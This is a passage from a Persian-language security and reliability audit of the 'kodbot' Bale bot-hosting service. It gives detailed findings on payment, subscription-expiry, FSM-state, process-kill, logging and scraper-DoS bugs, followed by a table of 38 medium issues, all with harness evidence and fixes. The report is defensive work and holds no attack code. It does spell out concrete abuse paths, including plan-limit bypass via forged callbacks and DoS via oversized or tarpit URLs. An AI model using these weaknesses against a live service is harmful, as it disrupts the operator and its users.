- **راهکار اصلاح:** فعال‌سازی پس از پرداخت هرگز نباید به موفقیت مصرف کد وابسته باشد: کل _activate_subscription (ثبت payments، به‌روزرسانی users، مصرف کد) در یک تراکنش واحد انجام شود و مصرف کد با 'INSERT OR IGNORE' + UPDATE شرطی انجام شود؛ اگر مصرف کد شکست خورد، اشتراک فعال و به مدیر اطلاع داده شود. در handle_pay_now پس از ارسال فاکتور state پاک یا با شناسه‌ی فاکتور قفل شود (بخش commerce).
- **شواهد:** Harness: create_discount_code(max_uses=1) → _activate_subscription(222,...,discount_code_id=cid,charge_id='C1') موفق؛ همان کاربر با charge_id='C3' → IntegrityError: UNIQUE constraint failed: discount_uses.code_id, discount_uses.user_id؛ جدول payments فقط C1 و C2 را دارد (C3 پرداخت‌شده ثبت نشد).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-14 — انقضای اشتراک (plan_expires_at) هیچ‌جا جز web_scrape اعمال نمی‌شود؛ پلن پولی برای همیشه می‌ماند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-02
- **فایل و محل دقیق:**
  - `kodbot/access/plans.py` — check_plan_limit (L10-L43)، get_effective_plan (L46-L50)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/requests.py`, `kodbot/handlers/admin/users.py`, `kodbot/handlers/commerce/shop.py`, `kodbot/handlers/community/profile.py`, `kodbot/handlers/libraries.py`, `kodbot/handlers/web/projects.py`, `kodbot/services/discounts.py`, `kodbot/services/hosting/code_analysis.py`, `kodbot/services/hosting/process.py`, `kodbot/services/web_scrape.py`
- **توضیح مشکل:** _activate_subscription پلن و plan_expires_at را ثبت می‌کند، اما check_plan_limit و همه‌ی مصرف‌کننده‌های PLANS مستقیماً users.plan را می‌خوانند و هیچ زمان‌بند/مسیری پلن منقضی را به free برنمی‌گرداند. فقط services/web_scrape._get_scrape_limit انقضا را چک می‌کند (و NULL را free حساب می‌کند) که با بقیه ناسازگار است.
- **شرایط وقوع:** کاربری یک بار اشتراک ماهانه بخرد؛ بعد از گذشت تاریخ انقضا همچنان سقف ربات/کتابخانه/حافظه/وب‌دستیار/اولویت پلن پولی را دارد.
- **تأثیر احتمالی:** از بین رفتن کامل مدل اشتراک (درآمد)، ناسازگاری بین بخش‌ها (اسکرپ free ولی بقیه حرفه‌ای).
- **دلیل قرار گرفتن در سطح ضروری:** یکپارچگی پرداخت/اشتراک — قابلیت اصلی پولی عملاً شکسته است.
- **راهکار اصلاح:** یک resolver واحد get_effective_plan_key(user_row) در access/plans.py: اگر plan != 'free' و plan_expires_at مقدار دارد و گذشته است → 'free'؛ اگر NULL (پلن‌های داده‌شده توسط مدیر/سازمانی) → همان plan. check_plan_limit و get_effective_plan از آن استفاده کنند و همه‌ی محل‌های PLANS.get(u['plan']) (process.py حافظه، web/projects، libraries، code_analysis، discounts، profile، shop، web_scrape) به آن مهاجرت کنند. در handlers/admin/users.py (L275) و admin/requests.py (L113) هنگام تعیین دستی پلن، plan_expires_at=NULL شود تا تاریخ کهنه‌ی قبلی پلن را بلافاصله منقضی نکند. باید هم‌زمان با G7-03 اصلاح شود.
- **شواهد:** Harness: user 7 با plan='professional' و plan_expires_at='2020-01-01' → check_plan_limit(7,'bots') = (True, 5) و get_effective_plan = '🔴 حرفه‌ای' در حالی که web_scrape._get_scrape_limit(7)['plan']='free'. rg 'plan_expires_at' فقط schema، payments، profile (نمایش) و web_scrape را نشان می‌دهد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-15 — هنگام راه‌اندازی همه‌ی آپدیت‌های در صف، از جمله successful_payment، دور ریخته می‌شوند

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-04, G8-09, G6-06
- **فایل و محل دقیق:**
  - `kodbot/app.py` — main (L85-L96)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/commerce/subscription.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** get_updates(offset=-1) فقط آخرین آپدیت را برمی‌گرداند و طبق قرارداد Bot API همه‌ی آپدیت‌های قبلی فراموش می‌شوند؛ سپس offset=last+1 همان آخری را هم تأیید می‌کند. هیچ آپدیتی پردازش نمی‌شود. هدف (نادیده گرفتن دکمه‌های کهنه) درست است، اما پیام‌های successful_payment که هنگام ری‌استارت/دیپلوی Railway رسیده‌اند هم بدون ثبت از بین می‌روند.
  - _جنبهی تکمیلی (G8-09):_ get_updates(offset=-1) فقط آخرین آپدیت را برمی‌گرداند و بقیه را تایید (forget) می‌کند؛ سپس offset=last+1 همان آخری را هم دور می‌اندازد. پیام successful_payment که در فاصله‌ی ری‌استارت/دیپلوی رسیده باشد پردازش نمی‌شود.
  - _جنبهی تکمیلی (G6-06):_ پیش از حلقه‌ی اصلی، get_updates(offset=-1) آخرین آپدیت را می‌گیرد و offset را بعد از آن قرار می‌دهد؛ یعنی همه‌ی آپدیت‌هایی که هنگام خاموشی/ری‌استارت در صف بله بوده‌اند تأیید و حذف می‌شوند — بدون استثنا برای پیام‌های successful_payment. اگر پرداخت بین پاسخ pre_checkout و تحویل successful_payment با ری‌استارت/deploy روی Railway هم‌زمان شود، پرداخت هرگز پردازش نمی‌شود.
- **شرایط وقوع:** پرداخت کاربر در بازه‌ی خاموشی/ری‌استارت/دیپلوی (یا کرش) کامل شود.
- **تأثیر احتمالی:** کاربر پول پرداخت کرده، اشتراک فعال نمی‌شود و هیچ رکوردی در payments نیست (از دست رفتن داده‌ی مالی؛ پیگیری فقط دستی).
- **دلیل قرار گرفتن در سطح ضروری:** از دست رفتن داده‌ی پرداخت موفق؛ احتمال کم ولی اثر مالی مستقیم.
- **راهکار اصلاح:** به‌جای offset=-1، صف را با offset صعودی (و timeout=0) تا انتها بخوانید؛ آپدیت‌های message دارای successful_payment را پردازش کنید (پردازش idempotent با کلید telegram_payment_charge_id — رجوع به hardening پرداخت) و بقیه را مثل الان دور بریزید؛ در نهایت offset=آخرین+1. تست با get_updates جعلی که یک payment و یک پیام معمولی برمی‌گرداند.
- **شواهد:** Harness: get_updates جعلی که برای offset=-1 فقط update 42 (پیام معمولی) را برمی‌گرداند (update 41=successful_payment قبل از آن در صف) → main() offsetهای [-1, 43] را درخواست کرد و processed=[] (هیچ آپدیتی پردازش نشد). کد L88-L90: `stale = get_updates(offset=-1, timeout=0)` … `offset = stale["result"][-1]["update_id"] + 1`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-16 — state ماشین FSM با /start، /menu، main_menu و دکمه‌های «انصراف» پاک نمی‌شود؛ پیام بعدی ادمین به عملیات حساس قبلی اعمال می‌شود (بازنویسی توکن پرداخت، پیام همگانی، پیام به کاربر)

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-06
- **فایل و محل دقیق:**
  - `kodbot/handlers/router.py` — handle_message /start و /menu (L99-L123)؛ community.route_callback main_menu (L64-L66)؛ ریشه در handlers/hosting/common._abort_managed_flow (L40-L49) که فقط MANAGED_FLOW_STATES را پاک می‌کند
- **فایلهای مرتبط دیگر:** `kodbot/db/user_state.py`, `kodbot/handlers/admin/communication.py`, `kodbot/handlers/admin/content.py`, `kodbot/handlers/admin/finance.py`, `kodbot/handlers/hosting/common.py`, `kodbot/handlers/routes/community.py`
- **توضیح مشکل:** تنها راه خروج از FSM در router فراخوانی _abort_managed_flow است که فقط stateهای استقرار/آپدیت/دیتابیس/env را پاک می‌کند. سایر stateها (change_payment_token، admin_broadcast_news، admin_send_user_msg، admin_edit_news، create_discount_*، ticket_subject، enter_discount_code، custom_lib_*، submit_challenge، ...) پس از /start، /menu یا دکمه‌ی منوی اصلی باقی می‌مانند. دکمه‌های «انصراف» این جریان‌ها هم به منوهایی می‌روند که state را پاک نمی‌کنند (مثلاً handle_change_payment_token دکمه‌ی انصراف را به payment_token_panel می‌برد). در نتیجه اولین پیام متنی بعدی، هر چه باشد، به‌عنوان ورودی همان عملیات اعمال می‌شود. همچنین state هیچ انقضایی ندارد.
- **شرایط وقوع:** مثال ۱: ادمین «تغییر توکن» را می‌زند، سپس «انصراف» و بعداً هر متنی می‌فرستد -> set_setting('payment_token', text). مثال ۲: ادمین «ارسال خبر همگانی» (admin_broadcast_news در L368-L371، بدون دکمه‌ی انصراف) را می‌زند، با /menu خارج می‌شود و بعد متنی می‌نویسد -> به همه‌ی کاربران ارسال می‌شود. مثال ۳: کاربر پس از /menu هر متنی بفرستد و به‌عنوان موضوع تیکت ثبت شود.
- **تأثیر احتمالی:** قطع کامل پرداخت‌ها با توکن پرداخت نامعتبر (بی‌صدا)، ارسال برگشت‌ناپذیر پیام همگانی ناخواسته به همه‌ی کاربران، ارسال پیام ناخواسته به کاربر هدف، ثبت داده‌ی ناخواسته؛ تجربه‌ی «گیرکردن» کاربر در یک جریان.
- **دلیل قرار گرفتن در سطح ضروری:** مسیر لغو یک مسیر اصلی است و شکست آن می‌تواند به قطعی پرداخت و اقدام برگشت‌ناپذیر جمعی منجر شود؛ طبق تعریف «مسیر اصلی خراب/قطعی» ضروری است.
- **راهکار اصلاح:** ریشه: یک تابع لغو عمومی (تعمیم _abort_managed_flow یا تابع جدید در hosting/common یا db/user_state) که staging را در صورت وجود پاک و سپس هر state را clear کند؛ router برای /start و /menu و callback main_menu از آن استفاده کند. دکمه‌های «انصراف» جریان‌های ادمین/کاربر به callbackی هدایت شوند که state را پاک می‌کند (یا منوهای مقصد در ابتدا clear_state کنند). اختیاری: انقضای state بر اساس updated_at (H03). تغییر رفتار: /menu دیگر جریان نیمه‌کاره‌ی غیرمیزبانی را حفظ نمی‌کند (باید مستند شود).
- **شواهد:** router.py L100-L101: if text.startswith("/start"): _abort_managed_flow(user_id); L120-L121: if text == "/menu": _abort_managed_flow(user_id); L125-L131: state = get_state(user_id) ... route(...). hosting/common.py L22-L27: MANAGED_FLOW_STATES = {"deploy_file", ..., "bot_env_wait_file"}؛ L40-L49: if st["state"] in MANAGED_FLOW_STATES: ... clear_state. admin.py L449-L452: elif st == "change_payment_token" and is_admin(user_id): set_setting("payment_token", text.strip()). handlers/admin/finance.py handle_change_payment_token: set_state(admin_id, "change_payment_token") و دکمه ("❌ انصراف", "payment_token_panel") که state را پاک نمی‌کند. admin.py L368-L371: admin_broadcast_news -> set_state(...) و edit_message بدون هیچ دکمه‌ی لغو؛ L622: state مربوط به handle_admin_news_input. db/user_state.get_state هیچ بررسی updated_at ندارد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-17 — اشتراک سالانه (yearly) فقط ۳۰ روز اعتبار می‌گیرد — ناسازگاری کلید مدت بین PLANS و payments

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-03, G8-03, G5-16
- **فایل و محل دقیق:**
  - `kodbot/services/payments.py` — _activate_subscription (L46-L48)؛ config/plans.py L66 و L97 (کلید 'yearly')
  - `kodbot/services/payments.py` — _activate_subscription (L46-L48)
  - `kodbot/services/payments.py` — _activate_subscription (L46-L48)
- **فایلهای مرتبط دیگر:** `kodbot/config/plans.py`, `kodbot/handlers/admin/settings.py`, `kodbot/handlers/commerce/subscription.py`, `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** PLANS مدت‌ها را 'monthly' و 'yearly' تعریف می‌کند ولی dur_days در payments فقط monthly/quarterly/biannual/annual را می‌شناسد؛ 'yearly' به پیش‌فرض ۳۰ روز می‌افتد. dur_fa در subscription.py هم 'yearly' ندارد (برچسب خام نمایش داده می‌شود).
  - _جنبهی تکمیلی (G8-03):_ PLANS برای basic و professional مدت‌های 'monthly' و 'yearly' دارد اما dur_days فقط کلیدهای monthly/quarterly/biannual/annual را می‌شناسد و dur_days.get(duration, 30) برای 'yearly' مقدار پیش‌فرض ۳۰ را برمی‌گرداند.
  - _جنبهی تکمیلی (G5-16):_ PLANS برای basic/professional دوره‌های 'monthly' و 'yearly' دارد (و پنل قیمت این بخش قیمت yearly را ویرایش می‌کند)، اما dur_days فقط monthly/quarterly/biannual/annual را می‌شناسد و `dur_days.get('yearly', 30)` مقدار ۳۰ روز می‌دهد. این باگ هنگام بررسی جریان قیمت‌گذاری پنل مدیر پیدا شد.
- **شرایط وقوع:** خرید پلن پایه/حرفه‌ای سالانه (۶۰۰٬۰۰۰ یا ۲٬۴۰۰٬۰۰۰ تومان).
- **تأثیر احتمالی:** کاربر پول یک سال را می‌دهد ولی انقضا یک ماه بعد ثبت و نمایش داده می‌شود؛ پس از اصلاح G7-02 کاربر بعد از ۳۰ روز واقعاً پلن را از دست می‌دهد.
- **دلیل قرار گرفتن در سطح ضروری:** خطای مالی مستقیم روی تراکنش پولی (یکپارچگی پرداخت).
- **راهکار اصلاح:** یک نگاشت واحد مدت→روز (و برچسب فارسی) در config/plans.py تعریف شود (monthly=30، yearly=365 و برای سازگاری annual/quarterly/biannual) و payments/subscription/routes/admin از همان استفاده کنند. مهاجرت داده: برای ردیف‌های payments با duration='yearly' و status='paid'، اگر کاربر هنوز همان پلن را دارد و plan_expires_at≈created_at+30d است، plan_expires_at=created_at+365d اصلاح شود (با بکاپ و گزارش).
- **شواهد:** Harness: _activate_subscription(9,'basic','yearly',600000,...) → plan_expires_at='2026-12-26' (امروز 2026-11-26) و پیام «📅 انقضا: 2026-12-26». کد: `dur_days = {"monthly": 30, "quarterly": 90, "biannual": 180, "annual": 365}`؛ `days = dur_days.get(duration, 30)`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-18 — ارسال SIGKILL به pid کهنه‌ی ذخیره‌شده در دیتابیس؛ کشتن پروسه‌ی نامرتبط (حتی خود کدبات یا ربات کاربر دیگر)

- **دسته:** پایداری | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-02
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — _terminate_bot_process (L51-L75)؛ tasks/watchdog.py (L85-L90)؛ process.start_bot_process (L101-L103)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/env_vars.py`, `kodbot/tasks/watchdog.py`
- **توضیح مشکل:** _terminate_bot_process همیشه os.kill(pid, 9) را روی pid ستون deployed_bots.pid اجرا می‌کند، بدون بررسی اینکه آن pid هنوز متعلق به همان ربات است. حتی وقتی شیء Popen درون‌حافظه‌ای وجود داشت و همین الان terminate()+wait() شد (پس pid آزاد شده)، باز هم kill روی همان pid زده می‌شود. watchdog هنگام رسیدن به سقف تلاش (L85-L90) و مسیر فایل‌ناموجود (L101-L103) status را error می‌کنند ولی pid را پاک نمی‌کنند، پس pid پروسه‌ی مرده برای همیشه در DB می‌ماند. پس از هر ری‌استارت کانتینر Railway شماره‌های pid از نو تخصیص می‌یابند و آن pid کهنه با احتمال زیاد به پروسه یا thread دیگری (در لینوکس kill روی TID کل پروسه را می‌کشد) تعلق دارد.
- **شرایط وقوع:** کاربر روی رباتی با وضعیت error (یا running در ۳۰ ثانیه‌ی اول بعد از ری‌استارت سرور) «توقف»، «ری‌استارت»، «استقرار دوباره» (که پیام خطا خودش توصیه می‌کند)، «حذف»، آپدیت یا عملیات دیتابیس را می‌زند.
- **تأثیر احتمالی:** SIGKILL با دسترسی کدبات به پروسه‌ی نامرتبط: قطع کامل کدبات (outage) یا کشتن ربات کاربر دیگر.
- **دلیل قرار گرفتن در سطح ضروری:** مسیر عادی کاربر می‌تواند باعث از کار افتادن کل سرویس یا آسیب به کاربر دیگر شود = ضروری.
- **راهکار اصلاح:** در _terminate_bot_process: اگر شیء Popen موجود بود فقط از آن استفاده شود (و بعد از wait هرگز kill روی pid زده نشود)؛ برای pid دیتابیسی (ربات‌های orphan) قبل از kill هویت سنجیده شود: /proc/<pid>/cmdline باید شامل file_path ربات باشد (یا یک نشانگر env مثل KODBOT_BOT_ID=<id> در /proc/<pid>/environ که در build_bot_env اضافه می‌شود)، و kill روی process group (os.killpg) انجام شود. در همه‌ی مسیرهایی که status را error/stopped می‌کنند (watchdog L85-L90، process L101-L103) pid=NULL شود. از signal.SIGKILL به‌جای عدد 9 استفاده شود.
- **شواهد:** هارنس (DATA_DIR موقت، os.kill جایگزین ثبت‌کننده): ۶ کرش پیاپی در watchdog → status='error', pid=999999 باقی ماند. سپس bot_processes.clear() (شبیه‌سازی ری‌استارت سرور) و stop_bot_service(1, owner_id=500) → os.kill calls: [(999999, 9)]. همچنین پس از restart_bot_service و stop_bot_service عادی (Popen درون‌حافظه‌ای terminate+wait شد) باز هم os.kill(999999, 9) فراخوانی شد. کد: L66-L69 'pid = bot_row['pid'] ... os.kill(pid, 9)'؛ watchdog L86-L88 فقط 'UPDATE deployed_bots SET status='error''.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-19 — حلقه‌ی بی‌پایان stream_logs برای ربات پرلاگ: ارسال سند هر ۵ ثانیه و رشد نامحدود حافظه

- **دسته:** عملکرد | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-03
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/logs.py` — stream_logs (L108-L184)؛ core/runtime.bot_log_msgs (L10)
- **فایلهای مرتبط دیگر:** `kodbot/core/runtime.py`, `kodbot/handlers/hosting/deploy.py`, `kodbot/handlers/hosting/update.py`, `kodbot/services/hosting/lifecycle.py`
- **توضیح مشکل:** تنها شرط پایان حلقه، ۶۰ ثانیه بدون لاگ جدید، حذف فایل لاگ یا خطاست؛ هیچ سقف زمانی یا تعداد ارسالی وجود ندارد. رباتی که حداقل یک خط در دقیقه لاگ می‌کند (مثلاً کتابخانه‌هایی که هر درخواست getUpdates را لاگ می‌کنند) باعث می‌شود کدبات تا ابد هر ۵ ثانیه یک sendDocument به کاربر بفرستد. log_lines هر خط جدید را اضافه می‌کند و هرگز کوتاه نمی‌شود (فقط ۲۰۰ خط آخر رندر می‌شود) و همان لیست در bot_log_msgs سراسری هم نگه داشته می‌شود، پس حتی بعد از پایان thread آزاد نمی‌شود. هر آپدیت/تأیید یک thread جدید اضافه می‌کند (چند stream هم‌زمان برای یک ربات).
- **شرایط وقوع:** هر ربات تأییدشده که مرتب لاگ می‌نویسد؛ پس از handle_admin_approve_deploy یا آپدیت (update.py L267/L356).
- **تأثیر احتمالی:** اسپم بی‌پایان کاربر، مصرف سهمیه‌ی نرخ API توکن مشترک کدبات (کندی/429 برای همه‌ی کاربران)، رشد حافظه‌ی پروسه‌ی اصلی تا OOM و توقف کل سرویس.
- **دلیل قرار گرفتن در سطح ضروری:** DoS/outage قابل‌ایجاد با رفتار عادی یک ربات = ضروری.
- **راهکار اصلاح:** سقف کل مدت (مثلاً ۲ تا ۳ دقیقه) و سقف تعداد ارسال برای stream؛ نگه‌داری خطوط با collections.deque(maxlen=200)؛ حذف bot_log_msgs (فقط‌نوشتنی)؛ جلوگیری از stream موازی برای یک bot_id با یک set محافظت‌شده؛ خواندن تکه‌ی جدید با سقف بایت.
- **شواهد:** هارنس: stream_logs(1,500,'mybot') با time.sleep جعلی که هر سیکل یک خط یکتا به bot_1.log اضافه می‌کند → 200 فراخوانی sendDocument در 200 سیکل (~۱۶.۶ دقیقه) و حلقه هنوز در حال اجرا بود تا probe آن را قطع کرد. با ۵۰ خط در هر سیکل، len(bot_log_msgs[1]['log_lines']) = 10001. کد L135 'while True:'، L164 'log_lines.append(...)'، L123-L127 ذخیره در bot_log_msgs.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-20 — DoS در scraper: دانلود بدون سقف حجم، بدون مهلت کل و تعداد asset نامحدود در thread‌های پردازش آپدیت

- **دسته:** عملکرد | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-02
- **فایل و محل دقیق:**
  - `kodbot/services/web_scrape.py` — _extract_site_zip (L70-L72 resp.text، L80-L104 fetch_asset/حلقه‌ها، L121)؛ handle_web_scrape_url_input در handlers/web/tools.py L137-L138
- **فایلهای مرتبط دیگر:** `kodbot/handlers/web/tools.py`
- **توضیح مشکل:** session.get(url, timeout=15) بدون stream و بدون سقف اندازه است و resp.text کل بدنه را در حافظه بارگذاری می‌کند؛ max_bytes فقط بعد از دانلود هر asset و فقط برای «شروع» asset بعدی بررسی می‌شود (r.content کامل خوانده می‌شود). timeout در requests مهلت هر read است نه کل درخواست، پس پاسخ قطره‌چکانی می‌تواند بی‌نهایت طول بکشد. تعداد asset محدود نیست و پاسخ‌های غیر 200 به total_size اضافه نمی‌شوند، پس صفحه‌ای با هزاران src کند/404 هزاران درخواست ۱۰ ثانیه‌ای ایجاد می‌کند. همه‌ی این کار به‌صورت همزمان داخل یکی از ۱۶ worker مشترک ThreadPoolExecutor در app.main اجرا می‌شود. حجم ZIP نهایی نیز عملاً محدود نیست (صفحه‌ی اصلی بدون سقف) و فایل review روی Volume نوشته می‌شود.
- **شرایط وقوع:** کاربر URL یک فایل بسیار بزرگ (چند گیگابایت)، یک سرور tarpit، یا صفحه‌ای با هزاران asset را برای استخراج می‌فرستد؛ به‌خاطر G6-03 این کار برای هر کاربر نامحدود تکرارپذیر است.
- **تأثیر احتمالی:** OOM و kill شدن کل پروسه‌ی کدبات روی Railway (و توقف همه‌ی ربات‌های میزبانی‌شده)، یا اشغال همه‌ی ۱۶ worker و از کار افتادن کامل پاسخ‌گویی ربات؛ پر شدن دیسک Volume.
- **دلیل قرار گرفتن در سطح ضروری:** قطعی/DoS کل سرویس توسط یک کاربر عادی؛ بحرانی.
- **راهکار اصلاح:** در _extract_site_zip: stream=True و خواندن با iter_content تا سقف max_bytes (قطع اتصال در صورت عبور، با بررسی Content-Length)، مهلت کل (deadline) برای کل عملیات، سقف تعداد asset (مثلاً 50) و حذف تکراری‌ها بعد از urljoin؛ اعمال سقف روی صفحه‌ی اصلی هم. در tools.py: اجرای scrape در یک executor/semaphore جداگانه با ظرفیت کم (مثلاً ۲) تا workerهای آپدیت اشغال نشوند و رد درخواست همزمان دوم یک کاربر.
- **شواهد:** آزمایش harness با Session جعلی: صفحه با 501 تگ img (پاسخ 404) → 502 فراخوانی GET به‌صورت سریالی با timeout=10 هرکدام؛ truncated=False (چون 404ها حجم ندارند). کد: `resp = session.get(url, timeout=15)`، `html_content = resp.text`، `if asset_url in downloaded or total_size >= max_bytes: return`، `downloaded[asset_url] = r.content`. app.py L98: ThreadPoolExecutor(max_workers=16).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

## ۳. مشکلات متوسط (Medium)

| شناسه | عنوان | فایل اصلی | دسته |
|---|---|---|---|
| M-01 | توکن ربات در لاگ‌ها ثبت می‌شود (خطاهای شبکه‌ی api و حلقه‌ی اصلی) | `kodbot/bale/client.py` | امنیتی |
| M-02 | پیش‌فرض‌های fail-open برای ADMIN_IDS و PAYMENT_TOKEN، parse شکننده و تکرار parse در managers | `kodbot/config/settings.py` | امنیتی |
| M-03 | دور زدن محدودیت پلن و فعال‌سازی در مسیرهای کتابخانه (میرور شخصی و کتابخانه‌ی اختصاصی) | `kodbot/handlers/routes/libraries.py` | امنیتی |
| M-04 | دور زدن محدودیت پلن و سقف تعداد پروژه‌ی وب با callback دست‌ساز (web_template:/use_template:) | `kodbot/handlers/web/projects.py` | امنیتی |
| M-05 | process_custom_lib_code با mappingهای اعتبارسنجی‌نشده (کلید خالی/کوتاه و مقدار طولانی) خروجی را منفجر می‌کند (DoS حافظه) و کد را خراب می‌کند | `kodbot/services/libraries.py` | امنیتی |
| M-06 | اتصال‌های SQLite هرگز صریحاً بسته نمی‌شوند و init_db به استفاده از اتصال پس از خروج از with وابسته است | `kodbot/db/connection.py` | دیتابیس |
| M-07 | رقابت در تأیید/رد بازو استور: قفل غیراتمی و UPDATE بدون شرط وضعیت باعث ثبت هم تأیید و هم رد می‌شود | `kodbot/handlers/admin/bot_store.py` | همزمانی |
| M-08 | state پیام همگانی بعد از اتمام ارسال پاک می‌شود و پیام‌های هم‌زمان (آلبوم یا ارسال دوباره) چند ارسال همگانی کامل راه می‌اندازند | `kodbot/handlers/admin/communication.py` | همزمانی |
| M-09 | تأیید/رد درخواست سازمانی بدون قفل، بدون UPDATE شرطی و بدون بررسی نوع درخواست | `kodbot/handlers/admin/requests.py` | همزمانی |
| M-10 | پایان رد استقرار بدون بررسی مجدد وضعیت؛ رد کردن رباتی که در همین فاصله تأیید و اجرا شده | `kodbot/handlers/hosting/deploy.py` | همزمانی |
| M-11 | تأیید استقرار اتمیک نیست و نوع درخواست را بررسی نمی‌کند؛ اجرای دو پروسه‌ی هم‌زمان و پروسه‌ی یتیم | `kodbot/handlers/hosting/deploy.py` | همزمانی |
| M-12 | شرط مسابقه در آپلود هم‌زمان چند فایل: ساخت چند staging و گم شدن فایل‌ها یا نقطه‌ی ورود | `kodbot/handlers/hosting/upload.py` | همزمانی |
| M-13 | دور زدن سقف کتابخانه‌ی پلن با درخواست‌های pending و تایید تکراری → اجرای همزمان نامحدود pip و اسپم مدیران | `kodbot/handlers/libraries.py` | همزمانی |
| M-14 | start_bot_process پروسه‌ی زنده‌ی قبلی را بدون توقف بازنویسی می‌کند؛ پروسه‌ی تکراری یتیم و غیرقابل‌کنترل | `kodbot/services/hosting/process.py` | همزمانی |
| M-15 | _mark_locked اتمیک نیست (SELECT سپس UPSERT) و قفل رسیدگی تکراری را تضمین نمی‌کند | `kodbot/services/request_locks.py` | همزمانی |
| M-16 | بعد از ری‌استارت، مدیران افزوده‌شده (extra) در settings.ADMIN_IDS نیستند و اعلان‌های تأیید را دریافت نمی‌کنند | `kodbot/access/admins.py` | منطقی |
| M-17 | حذف آخرین کانال اجباری ممکن نیست؛ کانال پیش‌فرض @koddan دوباره اعمال می‌شود | `kodbot/access/membership.py` | منطقی |
| M-18 | check_activation در حالت 'ready' کاربر را فعال نمی‌کند؛ کاربر واجد شرایط با /start منو می‌بیند ولی گیر می‌کند | `kodbot/access/membership.py` | منطقی |
| M-19 | تنظیمات REQUIRED_INVITES، INVITE_BASE و CHANNEL_USERNAME بعد از ری‌استارت به پیش‌فرض کد برمی‌گردند | `kodbot/config/settings.py` | منطقی |
| M-20 | در تأیید استقرار، ربات پیش از نصب کتابخانه‌ها اجرا می‌شود؛ کرش ImportError و رسیدن به سقف ری‌استارت | `kodbot/handlers/hosting/deploy.py` | منطقی |
| M-21 | mappingهای کتابخانه‌ی اختصاصی هرگز ذخیره نمی‌شوند؛ کتابخانه همیشه با mapping خالی ثبت می‌شود | `kodbot/handlers/routes/libraries.py` | منطقی |
| M-22 | دعوت برای کاربران قدیمی هم شمرده می‌شود (نبود بررسی «کاربر جدید») و inviter بررسی نمی‌شود | `kodbot/handlers/start.py` | منطقی |
| M-23 | قابلیت «افزودن متن» همیشه شکست می‌خورد و کاربر در state گیر می‌کند | `kodbot/handlers/web/editor.py` | منطقی |
| M-24 | آیتم خریداری‌شده‌ی «حافظه اضافی» (extra_memory_mb) هرگز در سقف حافظه‌ی ربات اعمال نمی‌شود | `kodbot/services/hosting/process.py` | منطقی |
| M-25 | نصب خودکار پس از تأیید استقرار ردیف تکراری library_installs می‌سازد و سهمیه‌ی کتابخانه‌ی کاربر را به‌اشتباه پر می‌کند | `kodbot/services/hosting/requirements.py` | منطقی |
| M-26 | اسکن import نام ماژول را مستقیم به‌عنوان نام پکیج pip نصب می‌کند (نصب پکیج اشتباه/squatting) | `kodbot/services/hosting/requirements.py` | منطقی |
| M-27 | قرعه‌کشی انجام‌شده دوباره قابل اجراست و جوایز تکرار می‌شوند | `kodbot/services/lottery.py` | منطقی |
| M-28 | فعال‌سازی اشتراک idempotent نیست: successful_payment تکراری یا دو کلیک همزمان در مسیر رایگان، اشتراک/امتیاز/رکورد پرداخت را دوبار ثبت می‌کند | `kodbot/services/payments.py` | منطقی |
| M-29 | محدودیت scraper برای پلن‌های بدون تاریخ انقضا (اعطای دستی ادمین و Enterprise) به پلن رایگان سقوط می‌کند | `kodbot/services/web_scrape.py` | منطقی |
| M-30 | شمارنده‌ی ری‌استارت watchdog هرگز کاهش/ریست نمی‌شود؛ ربات سالم با کرش‌های پراکنده برای همیشه error می‌شود | `kodbot/tasks/watchdog.py` | منطقی |
| M-31 | تبدیل تاریخ خورشیدی و نام روز هفته هر دو نادرست‌اند | `kodbot/utils/jalali.py` | منطقی |
| M-32 | staging جریان قبلی هنگام شروع جریان دیگر رها می‌شود؛ مصرف دیسک بدون سقف تا ۲۴ ساعت | `kodbot/handlers/hosting/deploy.py` | پایداری |
| M-33 | Media Server عمومی بدون timeout سوکت، بدون سقف thread و با خواندن کل فایل در حافظه (DoS روی کل پروسه) | `kodbot/media/server.py` | پایداری |
| M-34 | نشت file descriptor فایل لاگ در هر اجرای ربات | `kodbot/services/hosting/process.py` | پایداری |
| M-35 | درخواست آپدیت در وضعیت 'processing' پس از کرش هرگز پاک/لغو نمی‌شود | `kodbot/services/hosting/updates.py` | پایداری |
| M-36 | هر استثنا در زمان‌بند هفتگی thread را برای همیشه متوقف می‌کند | `kodbot/tasks/weekly.py` | پایداری |
| M-37 | خروجی ZIP کامل ربات: پردازش سنگین هم‌روند در worker، بدون سقف حجم، کپی خام DB در حال نوشتن و بدون گزارش خطا | `kodbot/handlers/hosting/bots.py` | عملکرد |
| M-38 | ارسال هم‌روند تک‌تک فایل‌های پروژه به هر مدیر داخل worker؛ اشغال thread pool و سیل پیام | `kodbot/handlers/hosting/deploy.py` | عملکرد |
